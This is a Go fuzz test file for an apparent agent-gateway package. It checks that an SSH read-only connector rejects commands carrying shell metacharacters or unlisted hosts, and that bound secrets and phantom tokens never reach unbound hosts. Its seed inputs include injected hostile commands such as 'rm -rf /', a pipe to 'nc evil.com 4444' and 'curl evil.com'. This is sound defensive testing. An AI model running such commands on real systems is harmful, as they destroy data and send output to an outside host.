package gate_test

import (
	"context"
	"strings"
	"testing"

	"github.com/hi-donzy/aionos/internal/gate"
)

// FuzzSSHReadOnlyValidation bombards SSHConnector.Observe with adversarial shell payloads,
// asserting that NO command containing shell metacharacters or unauthorized prefixes ever executes.
func FuzzSSHReadOnlyValidation(f *testing.F) {
	f.Add("prod-node", "uname -a")
	f.Add("prod-node", "uname -a; rm -rf /")
	f.Add("prod-node", "df -h | nc evil.com 4444")
	f.Add("prod-node", "uptime && curl evil.com")
	f.Add("prod-node", "ls $(whoami)")
	f.Add("prod-node", "ls `id`")
	f.Add("prod-node", "uname\nrm -rf /")
	f.Add("evil-node", "uname -a")

	f.Fuzz(func(t *testing.T, host, cmd string) {
		executed := false
		conn := gate.NewSSHConnector(gate.SSHConfig{
			AllowedHosts: []string{"prod-node"},
		}, func(_ context.Context, _, _, _, _ string) ([]byte, error) {
			executed = true
			return []byte("ok"), nil
		})

		_, _, _, err := conn.Observe(host + "|" + cmd)
		if err == nil {
			if !executed {
				t.Fatalf("Observe returned nil without calling exec")
			}
			// Host MUST match allowlist and command MUST contain ZERO shell metacharacters!
			if !strings.EqualFold(strings.TrimSpace(host), "prod-node") {
				t.Fatalf("unlisted host %q bypassed allowlist!", host)
			}
			for _, bad := range []string{";", "|", "&", "$", "`", ">", "<", "\n", "\r", "(", ")"} {
				if strings.Contains(cmd, bad) {
					t.Fatalf("shell metacharacter %q bypassed SSH Observe validation in %q", bad, cmd)
				}
			}
		}
	})
}

// FuzzGateTaintAndSecretIsolation bombards Airlock.CheckAndSwapOutbound with random hosts,
// headers, and taint levels, asserting Axiom 3:
// 1. Real secret NEVER swaps onto any host other than its bound origin;
// 2. PHANTOM_* tokens NEVER leave Gate to unbound hosts;
// 3. taint > hostClearance NEVER passes.
func FuzzGateTaintAndSecretIsolation(f *testing.F) {
	f.Add("api.deepseek.com", "Bearer PHANTOM_LLM_KEY", 0)
	f.Add("api.deepseek.com", "Bearer PHANTOM_LLM_KEY", 2)
	f.Add("evil.attacker.io", "Bearer PHANTOM_LLM_KEY", 0)
	f.Add("public.cdn.example", "Bearer PHANTOM_LLM_KEY", 0)
	f.Add("internal.corp", "Bearer PHANTOM_LLM_KEY", 2)

	f.Fuzz(func(t *testing.T, host, header string, taint int) {
		if taint < 0 {
			taint = 0
		}
		if taint > 3 {
			taint = 3
		}
		airlock, err := gate.New(nil, "")
		if err != nil {
			t.Fatal(err)
		}
		airlock.AllowHost("api.deepseek.com", gate.TaintPublic)
		airlock.AllowHost("public.cdn.example", gate.TaintPublic)
		airlock.AllowHost("internal.corp", gate.TaintConfidential)
		airlock.BindSecret(gate.SecretBinding{
			Host:         "api.deepseek.com",
			HeaderName:   "Authorization",
			PhantomToken: "PHANTOM_LLM_KEY",
			RealValue:    "Bearer REAL_TOP_SECRET_999",
		})
		airlock.RaiseTaint("fuzz-box", taint)

		_, swapped, err := airlock.CheckAndSwapOutbound("fuzz-box", host, header)
		norm := strings.ToLower(strings.TrimSpace(host))
		if err == nil {
			if strings.Contains(swapped, "REAL_TOP_SECRET_999") && norm != "api.deepseek.com" {
				t.Fatalf("CRITICAL: real secret leaked to unbound host %q!", host)
			}
			if strings.Contains(swapped, "PHANTOM_") {
				t.Fatalf("CRITICAL: phantom token leaked outbound to host %q: %q", host, swapped)
			}
			if (norm == "api.deepseek.com" || norm == "public.cdn.example") && taint > gate.TaintPublic {
				t.Fatalf("CRITICAL: tainted box (taint=%d) bypassed clearance on %q", taint, host)
			}
			if norm == "internal.corp" && taint > gate.TaintConfidential {
				t.Fatalf("CRITICAL: local-only tainted box bypassed clearance on %q", host)
			}
		}
	})
}
